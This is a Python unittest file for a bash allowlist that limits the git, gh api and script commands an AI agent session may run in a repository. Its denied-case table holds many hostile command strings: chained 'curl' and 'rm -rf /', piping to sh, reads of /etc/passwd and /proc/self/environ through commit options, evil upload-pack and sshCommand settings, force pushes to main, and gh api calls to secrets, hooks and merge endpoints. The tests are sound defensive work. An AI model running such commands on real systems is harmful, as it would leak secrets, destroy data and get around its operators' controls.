"""Bash allowlist (docs/CONTRACTS.md section 10): allowed forms and adversarial cases."""

import os
import shutil
import sys
import tempfile
import unittest

from tests.hooks import support

sys.path.insert(0, os.path.join(support.REPO, "scripts"))
from lib import bash_policy  # noqa: E402

SLUG = support.SLUG

ALLOWED = [
    # git, read and stage
    "git status",
    "git status --porcelain",
    "git status -sb",
    "git diff",
    "git diff --stat origin/main...HEAD",
    "git diff --cached -- cards/B-2026w43-01.md",
    "git diff --text --no-ext-diff",
    "git log --oneline -n 5",
    "git log --format=%h origin/main..HEAD",
    "git log --no-textconv -p -1",
    "git show HEAD:memory/INDEX.md",
    "git show --stat HEAD~1",
    "git show HEAD^",
    "git add cards/B-2026w43-01.md drafts/",
    "git add -A",
    'git commit -m "Add card B-2026w43-01 for the cards folder"',
    "git commit -am draft",
    "git commit -mFix",
    "git commit --fixup HEAD -m x",
    "git add -u",
    "git rev-parse HEAD",
    "git rev-parse --abbrev-ref HEAD",
    "git ls-files cards",
    "git grep -l content_writer -- cards",
    'git grep -l "agent: content_writer" -- cards',
    "git grep -n -e Bottleneck origin/main -- drafts",
    "git grep --count x",
    "git merge-base origin/main HEAD",
    "git cat-file -p HEAD",
    "git remote get-url origin",
    # git, branches
    "git branch",
    "git branch --show-current",
    "git branch -a",
    "git branch --list 'claude/*'",
    "git branch --contains HEAD",
    "git branch claude/make/2026-10-20/B-2026w43-01",
    "git branch claude/make/2026-10-20/B-2026w43-01 origin/main",
    "git checkout claude/make/2026-10-20/B-2026w43-01",
    "git checkout -b claude/make/2026-10-20/B-2026w43-01",
    "git checkout -b claude/t0/2026-10-20 origin/main",
    "git checkout -q -b claude/smoke --track origin/claude/smoke",
    "git checkout -- drafts/a.md",
    "git checkout -- .",
    "git switch claude/smoke",
    "git switch -c claude/smoke",
    "git switch -c claude/plan/2026-10-20 origin/main",
    "git switch --create claude/intake/2026-10-20",
    "git restore drafts/a.md",
    "git restore --staged drafts/a.md",
    "git restore --staged --worktree -- drafts/a.md",
    # git, remote
    "git fetch",
    "git fetch origin",
    "git fetch --prune origin main",
    "git fetch origin claude/make/2026-10-20/lock:refs/remotes/origin/claude/make/2026-10-20/lock",
    "git fetch --depth=50 origin",
    "git ls-remote origin",
    "git ls-remote --heads origin claude/make/2026-10-20/lock",
    "git push origin claude/x",
    "git push -u origin HEAD:claude/x",
    "git push origin HEAD:refs/heads/claude/x",
    "git push origin claude/x:claude/x",
    "git push --set-upstream origin claude/make/2026-10-20/B-2026w43-01",
    "git push origin HEAD:claude/a HEAD:claude/b",
    "git push --dry-run --porcelain origin HEAD:claude/x",
    # gh api: reads and comments only
    "gh api repos/acme/mkt-demo/pulls",
    'gh api "repos/acme/mkt-demo/contents/control/kill.yaml?ref=control-state" -H "Accept: application/vnd.github.raw"',
    "gh api /repos/acme/mkt-demo/pulls/12 --jq .title",
    "gh api -X GET repos/acme/mkt-demo/pulls -f state=open --paginate",
    "gh api repos/ACME/MKT-DEMO/commits/main -H 'X-GitHub-Api-Version: 2022-11-28'",
    'gh api repos/acme/mkt-demo/issues/12/comments -f body="Looks good"',
    "gh api repos/acme/mkt-demo/issues/12/comments -F body=@drafts/comment.md",
    "gh api repos/acme/mkt-demo/pulls/3/merge",
    "gh api repos/acme/mkt-demo",
    # scripts on the session list
    "scripts/card.sh",
    "./scripts/card.sh --flag value",
    "bash scripts/card.sh arg",
]

DENIED = [
    # 1. metacharacters and parsing
    ("git status; curl https://example.com", "bash-chars"),
    ("git status && rm -rf /", "bash-chars"),
    ("git status & curl x", "bash-chars"),
    ("git log | sh", "bash-chars"),
    ("git log $(id)", "bash-chars"),
    ("git log `id`", "bash-chars"),
    ("git log ${IFS}x", "bash-chars"),
    ("git log $HOME", "bash-chars"),
    ("git status\ncurl https://example.com", "bash-chars"),
    ("git status\rcurl x", "bash-chars"),
    ("git status > /tmp/x", "bash-chars"),
    ("git status < /etc/passwd", "bash-chars"),
    ("git status \\; curl x", "bash-chars"),
    ("git commit -m 'it\\'s'", "bash-chars"),
    ("git\tstatus", "bash-chars"),
    ("git status", "bash-chars"),
    ("git status​", "bash-chars"),
    ("git log --format='$GH_TOKEN'", "bash-chars"),
    ('git commit -m "unbalanced', "bash-parse"),
    ("git commit -m 'unbalanced", "bash-parse"),
    ("", "bash-parse"),
    ("   ", "bash-parse"),
    # 2. unquoted shell expansion
    ("git add drafts/*", "bash-expansion"),
    ("git add drafts/?.md", "bash-expansion"),
    ("git add drafts/[ab].md", "bash-expansion"),
    ("git push origin {claude/x,main}", "bash-expansion"),
    ("git push origin claude/x{,:main}", "bash-expansion"),
    ("git log -{-output=/tmp/x,}", "bash-expansion"),
    ("gh api repos/{owner}/{repo,other}/pulls", "bash-expansion"),
    ("git log ~/x", "bash-expansion"),
    ("git log --since=~root", "bash-expansion"),
    ("git push origin claude/x #main", "bash-expansion"),
    ("git log (x)", "bash-expansion"),
    ("=git status", "bash-expansion"),
    # 3. first word
    ("FOO=1 git status", "bash-command"),
    ("GIT_DIR=/tmp git status", "bash-command"),
    ("env git status", "bash-command"),
    ("exec git status", "bash-command"),
    ("command git status", "bash-command"),
    ("time git status", "bash-command"),
    ("/usr/bin/git status", "bash-command"),
    ("curl https://example.com", "bash-command"),
    ("wget https://example.com", "bash-command"),
    ("python3 -c print", "bash-command"),
    ("/bin/sh scripts/ok.sh", "bash-command"),
    ("sh scripts/ok.sh", "bash-command"),
    ("cd drafts", "bash-command"),
    ("rm -rf drafts", "bash-command"),
    ("cat /etc/passwd", "bash-command"),
    ("echo hi", "bash-command"),
    # the doer main session cannot search with these (review F2): git ls-files and git grep instead
    ('grep -rl "agent: content_writer" cards', "bash-command"),
    ('find cards -name "x.md"', "bash-command"),
    ("ls plan", "bash-command"),
    # 4. git global options and denied options
    ("git -c core.sshCommand=evil fetch", "bash-git"),
    ("git -C /tmp status", "bash-git"),
    ("git --git-dir=/tmp/x status", "bash-git"),
    ("git --work-tree=/ status", "bash-git"),
    ("git --exec-path=/tmp status", "bash-git"),
    ("git --no-pager log", "bash-git"),
    ("git -p log", "bash-git"),
    ("git", "bash-git"),
    ("git log -c", "bash-git"),
    ("git show -C HEAD", "bash-git"),
    # Options that read a file outside the repository, or stage an ignored file (review finding: the commit
    # message could carry /proc/self/environ to an agent branch). The skills use -m only.
    ("git commit -F /proc/self/environ", "bash-git"),
    ("git commit --file=/proc/self/environ", "bash-git"),
    ("git commit --file /etc/passwd", "bash-git"),
    ("git commit --fil=/etc/passwd", "bash-git"),
    ("git commit -aF /etc/passwd", "bash-git"),
    ("git commit --template=/etc/passwd -m x", "bash-git"),
    ("git commit -t /etc/passwd", "bash-git"),
    ("git commit --pathspec-from-file=/etc/x -m x", "bash-git"),
    ("git add --pathspec-from-file=/etc/x", "bash-git"),
    ("git add -f drafts/x.md", "bash-git"),
    ("git add --force drafts/x.md", "bash-git"),
    ("git add -Af", "bash-git"),
    ("git ls-files -X /etc/passwd", "bash-git"),
    ("git ls-files --exclude-from=/etc/passwd", "bash-git"),
    ("git commit -c HEAD", "bash-git"),
    ("git commit -ac HEAD", "bash-git"),
    ("git commit -CHEAD", "bash-git"),
    ("git status --config=x", "bash-git"),
    ("git fetch --upload-pack=evil origin", "bash-git"),
    ("git ls-remote --upload-pack=evil origin", "bash-git"),
    ("git diff --output=/tmp/x", "bash-git"),
    ("git log --outp=/tmp/x", "bash-git"),
    ("git log --output /tmp/x", "bash-git"),
    ("git diff --ext-diff", "bash-git"),
    ("git diff --ext", "bash-git"),
    ("git diff --no-index /etc/passwd drafts/x", "bash-git"),
    ("git diff /etc/passwd /dev/null", "bash-git"),
    ("git diff ../../etc/passwd drafts/x", "bash-git"),
    ("git log -- /etc/passwd", "bash-git"),
    ("git log --textconv -p", "bash-git"),
    ("git cat-file --filters HEAD:drafts/x", "bash-git"),
    ("git cat-file --textconv HEAD:drafts/x", "bash-git"),
    ("git rev-parse --git-dir", "bash-git"),
    ("git status --work-tree=/", "bash-git"),
    # 5. git subcommands outside the allowlist
    ("git config user.email x", "bash-git"),
    ("git reset --hard origin/main", "bash-git"),
    ("git stash", "bash-git"),
    ("git rebase origin/main", "bash-git"),
    ("git merge origin/main", "bash-git"),
    ("git pull", "bash-git"),
    ("git clone https://example.com/x.git", "bash-git"),
    ("git submodule update --init", "bash-git"),
    ("git apply drafts/x.patch", "bash-git"),
    ("git am drafts/x.patch", "bash-git"),
    ("git update-ref refs/heads/main HEAD", "bash-git"),
    ("git tag v1", "bash-git"),
    ("git worktree add /tmp/x", "bash-git"),
    ("git gc", "bash-git"),
    ("git help log", "bash-git"),
    ("git remote add evil https://example.com/x.git", "bash-git"),
    ("git remote get-url upstream", "bash-git"),
    ("git remote set-url origin https://example.com/x.git", "bash-git"),
    # git grep: no pager, no pattern file, no files outside the index
    ("git grep -O x", "bash-git"),
    ("git grep -lO x", "bash-git"),
    ("git grep --open-files-in-pager=vim x", "bash-git"),
    ("git grep --open x", "bash-git"),
    ("git grep -f drafts/patterns.txt", "bash-git"),
    ("git grep --file=drafts/patterns.txt", "bash-git"),
    ("git grep --no-index x", "bash-git"),
    ("git grep --textconv x", "bash-git"),
    ("git grep x -- /etc/passwd", "bash-git"),
    # 6. git push
    ("git push origin main", "bash-git-push"),
    ("git push origin HEAD:main", "bash-git-push"),
    ("git push origin HEAD:refs/heads/main", "bash-git-push"),
    ("git push origin HEAD:control-state", "bash-git-push"),
    ("git push origin HEAD:refs/tags/claude/x", "bash-git-push"),
    ("git push origin HEAD:refs/remotes/claude/x", "bash-git-push"),
    ("git push origin +claude/x", "bash-git-push"),
    ("git push origin +HEAD:claude/x", "bash-git-push"),
    ("git push --force origin claude/x", "bash-git-push"),
    ("git push origin claude/x --force", "bash-git-push"),
    ("git push -f origin claude/x", "bash-git-push"),
    ("git push --force-with-lease origin claude/x", "bash-git-push"),
    ("git push --force-if-includes origin claude/x", "bash-git-push"),
    ("git push --mirror origin", "bash-git-push"),
    ("git push --all origin", "bash-git-push"),
    ("git push --tags origin claude/x", "bash-git-push"),
    ("git push --follow-tags origin claude/x", "bash-git-push"),
    ("git push --delete origin claude/x", "bash-git-push"),
    ("git push -d origin claude/x", "bash-git-push"),
    ("git push --prune origin claude/x", "bash-git-push"),
    ("git push --no-verify origin claude/x", "bash-git-push"),
    ("git push --receive-pack=evil origin claude/x", "bash-git-push"),
    ("git push --exec=evil origin claude/x", "bash-git-push"),
    ("git push --repo=evil claude/x", "bash-git-push"),
    ("git push -o ci.skip origin claude/x", "bash-git-push"),
    ("git push", "bash-git-push"),
    ("git push origin", "bash-git-push"),
    ("git push origin claude/x main", "bash-git-push"),
    ("git push origin :claude/x", "bash-git-push"),
    ("git push origin HEAD", "bash-git-push"),
    ("git push upstream claude/x", "bash-git-push"),
    ("git push https://example.com/x.git claude/x", "bash-git-push"),
    ("git push origin 'claude/*'", "bash-git-push"),
    ("git push origin HEAD:claude/../main", "bash-git-push"),
    ("git push origin HEAD:claude/x.lock", "bash-git-push"),
    ("git push origin HEAD:claude/", "bash-git-push"),
    ("git push origin HEAD:claude", "bash-git-push"),
    ("git push origin a:b:claude/x", "bash-git-push"),
    ("git push -- origin claude/x", "bash-git-push"),
    # 7. checkout, switch, branch, restore, fetch, ls-remote
    ("git checkout main", "bash-git"),
    ("git checkout origin/main", "bash-git"),
    ("git checkout HEAD~1", "bash-git"),
    ("git checkout -b main", "bash-git"),
    ("git checkout -b claude/x -b claude/y", "bash-git"),
    ("git checkout claude/x -- .claude/settings.json", "bash-git"),
    ("git checkout origin/main -- scripts/ok.sh", "bash-git"),
    ("git checkout -f claude/x", "bash-git"),
    ("git checkout --orphan claude/x", "bash-git"),
    ("git checkout --detach", "bash-git"),
    ("git checkout -p", "bash-git"),
    ("git checkout --", "bash-git"),
    ("git switch main", "bash-git"),
    ("git switch --detach origin/main", "bash-git"),
    ("git switch --orphan claude/x", "bash-git"),
    ("git switch -c main", "bash-git"),
    ("git switch --discard-changes claude/x", "bash-git"),
    ("git branch -D claude/x", "bash-git"),
    ("git branch -d claude/x", "bash-git"),
    ("git branch -f claude/x main", "bash-git"),
    ("git branch -m claude/x main", "bash-git"),
    ("git branch -c claude/x claude/y", "bash-git"),
    ("git branch main", "bash-git"),
    ("git branch --set-upstream-to=origin/main", "bash-git"),
    ("git branch --edit-description", "bash-git"),
    ("git branch -a claude/x", "bash-git"),
    ("git branch --contains -D claude/x", "bash-git"),
    ("git restore --source=claude/evil scripts/ok.sh", "bash-git"),
    ("git restore -s claude/evil scripts/ok.sh", "bash-git"),
    ("git restore", "bash-git"),
    ("git fetch evil", "bash-git"),
    ("git fetch https://example.com/x.git", "bash-git"),
    ("git fetch origin claude/x:main", "bash-git"),
    ("git fetch origin +claude/x:claude/y", "bash-git"),
    ("git fetch origin claude/evil:refs/remotes/origin/main", "bash-git"),
    ("git fetch --update-head-ok origin claude/x:claude/x", "bash-git"),
    ("git fetch --recurse-submodules origin", "bash-git"),
    ("git ls-remote https://example.com/x.git", "bash-git"),
    # 8. gh
    ("gh pr create --fill", "bash-gh"),
    ("gh issue list", "bash-gh"),
    ("gh repo view", "bash-gh"),
    ("gh auth token", "bash-gh"),
    ("gh", "bash-gh"),
    ("gh api", "bash-gh"),
    ("gh --repo acme/mkt-demo api repos/acme/mkt-demo", "bash-gh"),
    ("gh api graphql -f query=x", "bash-gh"),
    ("gh api /graphql", "bash-gh"),
    ("gh api repos/other/repo/pulls", "bash-gh"),
    ("gh api repos/acme/other/pulls", "bash-gh"),
    ("gh api repos/acme/mkt-demo/../../other/repo/pulls", "bash-gh"),
    ("gh api repos/acme/mkt-demo/./pulls", "bash-gh"),
    ("gh api repos/acme/mkt-demo//pulls", "bash-gh"),
    ("gh api repos/acme/mkt-demo/%2e%2e/x", "bash-gh"),
    ("gh api https://api.github.com/repos/acme/mkt-demo/pulls", "bash-gh"),
    ("gh api user", "bash-gh"),
    ("gh api orgs/acme/members", "bash-gh"),
    ("gh api -X PUT repos/acme/mkt-demo/pulls/1/merge", "bash-gh"),
    ("gh api -X DELETE repos/acme/mkt-demo/git/refs/heads/claude/x", "bash-gh"),
    ("gh api -X post repos/acme/mkt-demo/pulls -f head=claude/x", "bash-gh"),
    ("gh api -XPOST repos/acme/mkt-demo/pulls -f head=claude/x", "bash-gh"),
    ("gh api -X=POST repos/acme/mkt-demo/pulls -f head=claude/x", "bash-gh"),
    ("gh api repos/acme/mkt-demo/statuses/abc -f state=success", "bash-gh"),
    ("gh api repos/acme/mkt-demo/check-runs -f name=x -f head_sha=abc", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls/1/reviews -f event=APPROVE", "bash-gh"),
    ("gh api repos/acme/mkt-demo/merges -f base=main -f head=claude/x", "bash-gh"),
    ("gh api repos/acme/mkt-demo/dispatches -f event_type=x", "bash-gh"),
    ("gh api repos/acme/mkt-demo/actions/workflows/kill.yml/dispatches -f ref=main", "bash-gh"),
    ("gh api repos/acme/mkt-demo/actions/runs", "bash-gh"),
    ("gh api repos/acme/mkt-demo/actions/secrets", "bash-gh"),
    ("gh api repos/acme/mkt-demo/Actions/secrets", "bash-gh"),
    ("gh api repos/acme/mkt-demo/Hooks", "bash-gh"),
    ("gh api repos/acme/mkt-demo/actions/variables", "bash-gh"),
    ("gh api repos/acme/mkt-demo/dependabot/secrets", "bash-gh"),
    ("gh api repos/acme/mkt-demo/environments/prod/secrets", "bash-gh"),
    ("gh api repos/acme/mkt-demo/hooks", "bash-gh"),
    ("gh api repos/acme/mkt-demo/keys", "bash-gh"),
    ("gh api repos/acme/mkt-demo/collaborators", "bash-gh"),
    ("gh api repos/acme/mkt-demo/invitations", "bash-gh"),
    ("gh api repos/acme/mkt-demo/rulesets", "bash-gh"),
    ("gh api -X PUT repos/acme/mkt-demo/contents/x -f message=m -f content=Y", "bash-gh"),
    ("gh api repos/acme/mkt-demo/contents/x -f message=m -f content=Y", "bash-gh"),
    ("gh api repos/acme/mkt-demo/issues -f title=x", "bash-gh"),
    ("gh api repos/acme/mkt-demo/issues/1/comments -F body=@/etc/passwd", "bash-gh"),
    ("gh api repos/acme/mkt-demo/issues/1/comments -F body=@../outside.md", "bash-gh"),
    ("gh api repos/acme/mkt-demo/issues/1/comments -F body=@scripts/ok.sh", "bash-gh"),
    ("gh api repos/acme/mkt-demo/issues/1/comments -F body=@.claude/settings.json", "bash-gh"),
    ("gh api repos/acme/mkt-demo/issues/1/comments -F body=@-", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/trees --input -", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/trees --input /tmp/tree.json", "bash-gh"),
    ("gh api --hostname evil.example repos/acme/mkt-demo/pulls", "bash-gh"),
    ("gh api --hostname=evil.example repos/acme/mkt-demo/pulls", "bash-gh"),
    ("gh api --verbose repos/acme/mkt-demo", "bash-gh"),
    ("gh api --cache 1h repos/acme/mkt-demo", "bash-gh"),
    ("gh api -p corsair repos/acme/mkt-demo", "bash-gh"),
    ("gh api repos/acme/mkt-demo -- extra", "bash-gh"),
    ("gh api repos/acme/mkt-demo repos/acme/mkt-demo/pulls", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls -H 'Authorization: token x'", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls -H 'Host: evil.example'", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls -q env", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls --jq '.[0] + env'", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/refs -f ref=refs/heads/main -f sha=x", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/refs -f ref=refs/tags/claude/x -f sha=x", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/refs -f ref=refs/heads/claude/x -f ref=refs/heads/main -f sha=x", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/refs -F ref=@drafts/ref.txt -f sha=x", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/refs --input drafts/ref.json", "bash-gh"),
    ("gh api -X PATCH repos/acme/mkt-demo/git/refs/heads/main -f sha=x", "bash-gh"),
    ("gh api -X PATCH repos/acme/mkt-demo/git/refs/heads/claude/x -f sha=x -F force=true", "bash-gh"),
    ("gh api -X PATCH repos/acme/mkt-demo/pulls/1 -f state=closed", "bash-gh"),
    ("gh api -X PATCH repos/acme/mkt-demo/pulls/1 -f base=control-state", "bash-gh"),
    ("gh api -X PATCH repos/acme/mkt-demo/pulls/1 --input drafts/pr.json", "bash-gh"),
    ("gh api -X PATCH repos/acme/mkt-demo/issues/1 -f state=closed", "bash-gh"),
    ("gh api repos/acme/mkt-demo/issues/1/labels -f 'labels[]=overturned'", "bash-gh"),
    ("gh api repos/acme/mkt-demo/issues/1/labels -f 'labels[]=Gate'", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls -f head=main -f base=claude/x", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls -f head=other:claude/x -f base=main", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls -f base=main -f title=x", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls -f head=claude/x -f issue=5", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls --input drafts/pr.json", "bash-gh"),
    ("gh api -X POST repos/acme/mkt-demo/forks", "bash-gh"),
    # Pull requests and labels are written only inside scripts/open_pr.sh, git data never through gh api
    # (scripts/lock.sh pushes its lock ref with git; review F1/F2 github_git, D2, COMPAT.md item 232):
    # every step of the crafted-base attack is denied when called directly.
    ("gh api repos/acme/mkt-demo/git/blobs -F content=@drafts/a.md -f encoding=utf-8", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/trees --input drafts/tree.json", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/commits -f message=m -f tree=abc -f 'parents[]=def'", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/refs -f ref=refs/heads/claude/make/2026-10-20/base -f sha=abc123", "bash-gh"),
    ("gh api repos/acme/mkt-demo/git/refs -f ref=refs/heads/claude/make/2026-10-20/lock -f sha=abc123", "bash-gh"),
    ("gh api -X PATCH repos/acme/mkt-demo/git/refs/heads/claude/x -f sha=abc123", "bash-gh"),
    ("gh api repos/acme/mkt-demo/pulls -f head=claude/make/2026-10-20/B-2026w43-01 "
     "-f base=claude/make/2026-10-20/base", "bash-gh"),
    ("gh api repos/{owner}/{repo}/pulls -f head=claude/x -f base=main -f title=T -f body=B", "bash-gh"),
    ("gh api -X PATCH repos/acme/mkt-demo/pulls/12 -f title=New -f body=Text", "bash-gh"),
    ("gh api repos/acme/mkt-demo/issues/7/labels -f 'labels[]=T2'", "bash-gh"),
    ("gh api repos/acme/mkt-demo/issues/7/labels -f 'labels[]=promotion'", "bash-gh"),
    # 9. scripts
    ("scripts/../x.sh", "bash-script"),
    ("scripts/lib/nested.sh", "bash-script"),
    ("scripts/missing.sh", "bash-script"),
    ("scripts/link.sh", "bash-script"),
    ("scripts/ok.py", "bash-script"),
    ("./scripts/../scripts/ok.sh", "bash-script"),
    ("bash -c 'git status'", "bash-script"),
    ("bash -x scripts/ok.sh", "bash-script"),
    ("bash ./scripts/ok.sh", "bash-script"),
    ("bash scripts/lib/nested.sh", "bash-script"),
    ("bash", "bash-script"),
    ("bash drafts/evil.sh", "bash-script"),
    # D1: only the scripts the skills call; owner tools are denied to sessions
    ("scripts/ok.sh", "bash-script"),
    ("./scripts/ok.sh --flag value", "bash-script"),
    ("bash scripts/ok.sh arg", "bash-script"),
    ("scripts/init_control_state.sh", "bash-script"),
    ("bash scripts/init_control_state.sh", "bash-script"),
]


class BashPolicyTable(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.mkdtemp(prefix="mkt-bash-policy-")
        cls.root = support.make_root(cls.tmp)

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, True)

    def check(self, command, cwd=None):
        return bash_policy.check(command, SLUG, self.root, cwd=cwd or self.root)

    def test_case_count(self):
        self.assertGreaterEqual(len(ALLOWED) + len(DENIED), 60)

    def test_allowed(self):
        for cmd in ALLOWED:
            with self.subTest(cmd=cmd):
                self.assertEqual(self.check(cmd), (True, "", ""))

    def test_denied(self):
        for cmd, rule in DENIED:
            with self.subTest(cmd=cmd):
                ok, got_rule, reason = self.check(cmd)
                self.assertFalse(ok, cmd)
                self.assertEqual(got_rule, rule, "%r -> %r (%s)" % (cmd, got_rule, reason))
                self.assertTrue(reason)

    def test_scripts_must_run_from_the_root(self):
        ok, rule, _ = self.check("scripts/card.sh", cwd=os.path.join(self.root, "drafts"))
        self.assertEqual((ok, rule), (False, "bash-script"))
        ok, rule, _ = self.check("bash scripts/card.sh", cwd=os.path.join(self.root, "drafts"))
        self.assertEqual((ok, rule), (False, "bash-script"))

    def test_session_script_list(self):
        self.assertEqual(sorted(bash_policy.DOER_SCRIPTS), [
            "analytics.sh", "card.sh", "day0.sh", "fetch_control_memory.sh", "fetch_untrusted.sh",
            "lock.sh", "open_pr.sh", "read_snapshot.sh", "route.sh", "wake.sh"])
        for owner_tool in ("init_control_state.sh", "set_first_wake.sh", "export_agents.sh", "owner_merge.sh"):
            self.assertNotIn(owner_tool, bash_policy.DOER_SCRIPTS)

    def test_gh_file_reads_must_run_from_the_root(self):
        cmd = "gh api repos/acme/mkt-demo/issues/1/comments -F body=@drafts/c.md"
        self.assertTrue(self.check(cmd)[0])
        self.assertFalse(self.check(cmd, cwd=os.path.join(self.root, "drafts"))[0])

    def test_gh_file_symlink_out_of_doer_paths(self):
        os.symlink("../scripts/ok.sh", os.path.join(self.root, "drafts", "sneaky.md"))
        ok, rule, _ = self.check("gh api repos/acme/mkt-demo/issues/1/comments -F body=@drafts/sneaky.md")
        self.assertEqual((ok, rule), (False, "bash-gh"))

    def test_placeholders_and_unknown_slug(self):
        cmd = "gh api repos/{owner}/{repo}/pulls"
        self.assertTrue(bash_policy.check(cmd, None, self.root, cwd=self.root)[0])
        ok, rule, _ = bash_policy.check("gh api repos/acme/mkt-demo/pulls", None, self.root, cwd=self.root)
        self.assertEqual((ok, rule), (False, "bash-gh"))
        ok, rule, _ = self.check("gh api repos/{owner}/mkt-demo/pulls")
        self.assertEqual((ok, rule), (False, "bash-gh"))

    def test_non_string_command(self):
        ok, rule, _ = bash_policy.check(None, SLUG, self.root)
        self.assertEqual((ok, rule), (False, "bash-parse"))

    def test_claude_branch_names(self):
        good = ["claude/x", "claude/make/2026-10-20/B-2026w43-01", "claude/make/2026-10-20/lock", "claude/t0/2026-10-20"]
        bad = ["claude", "claude/", "main", "claude//x", "claude/../main", "claude/.x", "claude/x.lock",
               "claude/x.", "claude/x y", "Claude/x", "refs/heads/claude/x", "claude/x@{1}", "claude/*"]
        for name in good:
            self.assertTrue(bash_policy.is_claude_branch(name), name)
        for name in bad:
            self.assertFalse(bash_policy.is_claude_branch(name), name)


class PushSources(unittest.TestCase):
    def test_sources(self):
        cases = {
            "git push origin claude/t0/2026-10-18": ["claude/t0/2026-10-18"],
            "git push -u origin HEAD:claude/x": ["HEAD"],
            "git push origin HEAD:claude/a claude/b": ["HEAD", "claude/b"],
            "git push origin main": [],
            "git status": [],
        }
        for cmd, expected in cases.items():
            with self.subTest(cmd=cmd):
                self.assertEqual(bash_policy.push_sources(cmd), expected)


class BranchSources(unittest.TestCase):
    """git branch NAME START: its start point, which the hook checks as it checks a checkout (review of template
    PR #1, M2)."""

    def test_sources(self):
        cases = {
            "git branch claude/x HEAD~2": [("rev", "HEAD~2")],
            "git branch claude/x origin/main": [("rev", "origin/main")],
            "git branch --no-track claude/x origin/claude/y": [("rev", "origin/claude/y")],
            "git branch -t claude/x origin/claude/y": [("rev", "origin/claude/y")],
            "git branch claude/x": [],
            "git branch": [],
            "git branch -a": [],
            "git branch -r --list origin/claude/t0/2026-10-20": [],
            "git branch --list claude/a claude/b": [],
            "git branch main HEAD~2": [],
            "git branch claude/x HEAD~2 extra": [],
            "git switch -c claude/x HEAD~2": [],
            "git status": [],
        }
        for cmd, expected in cases.items():
            with self.subTest(cmd=cmd):
                self.assertEqual(bash_policy.branch_sources(cmd), expected)


class PushRefspecs(unittest.TestCase):
    def test_pairs(self):
        cases = {
            "git push origin claude/t0/2026-10-18": [("claude/t0/2026-10-18", "claude/t0/2026-10-18")],
            "git push -u origin HEAD:refs/heads/claude/x": [("HEAD", "claude/x")],
            "git push origin HEAD:claude/a claude/b": [("HEAD", "claude/a"), ("claude/b", "claude/b")],
            "git push origin HEAD:main": [],
            "git status": [],
        }
        for cmd, expected in cases.items():
            with self.subTest(cmd=cmd):
                self.assertEqual(bash_policy.push_refspecs(cmd), expected)


class StageScope(unittest.TestCase):
    def scope(self, cmd):
        s = bash_policy.stage_scope(cmd)
        return None if s is None else (s["sub"], s["pathspecs"], s["all"], s["update"], s["wide"])

    def test_add(self):
        self.assertEqual(self.scope("git add cards drafts"), ("add", ["cards", "drafts"], False, False, False))
        self.assertEqual(self.scope("git add -A"), ("add", [], True, False, False))
        self.assertEqual(self.scope("git add --al"), ("add", [], True, False, False))
        self.assertEqual(self.scope("git add -u"), ("add", [], False, True, False))
        self.assertEqual(self.scope("git add -- -odd"), ("add", ["-odd"], False, False, False))

    def test_commit(self):
        self.assertEqual(self.scope('git commit -m "a b"'), ("commit", [], False, False, False))
        self.assertEqual(self.scope("git commit -mFix"), ("commit", [], False, False, False))
        self.assertEqual(self.scope("git commit -am draft"), ("commit", [], False, False, True))
        self.assertEqual(self.scope("git commit --all -m x"), ("commit", [], False, False, True))
        self.assertEqual(self.scope("git commit -m x cards/a.md"), ("commit", ["cards/a.md"], False, False, True))
        self.assertEqual(self.scope("git commit -m x -- cards/a.md"), ("commit", ["cards/a.md"], False, False, True))
        self.assertEqual(self.scope("git commit --message x"), ("commit", [], False, False, False))
        self.assertEqual(self.scope("git commit --fixup HEAD"), ("commit", [], False, False, False))

    def test_other_commands(self):
        for cmd in ("git status", "git push origin claude/x", "git commit -F x", "git add -f x", "curl x"):
            with self.subTest(cmd=cmd):
                self.assertIsNone(bash_policy.stage_scope(cmd))


class WorktreeSources(unittest.TestCase):
    def test_sources(self):
        cases = {
            "git checkout claude/x": [("branch", "claude/x")],
            "git switch claude/x": [("branch", "claude/x")],
            "git checkout -b claude/x origin/claude/y": [("rev", "origin/claude/y")],
            "git switch -c claude/x claude/y": [("rev", "claude/y")],
            "git checkout -b claude/x": [],
            "git switch -c claude/x": [],
            "git checkout -- drafts/a.md": [],
            "git restore drafts/a.md": [],
            "git status": [],
            "git checkout main": [],
            "curl x": [],
        }
        for cmd, expected in cases.items():
            with self.subTest(cmd=cmd):
                self.assertEqual(bash_policy.worktree_sources(cmd), expected)


if __name__ == "__main__":
    unittest.main()
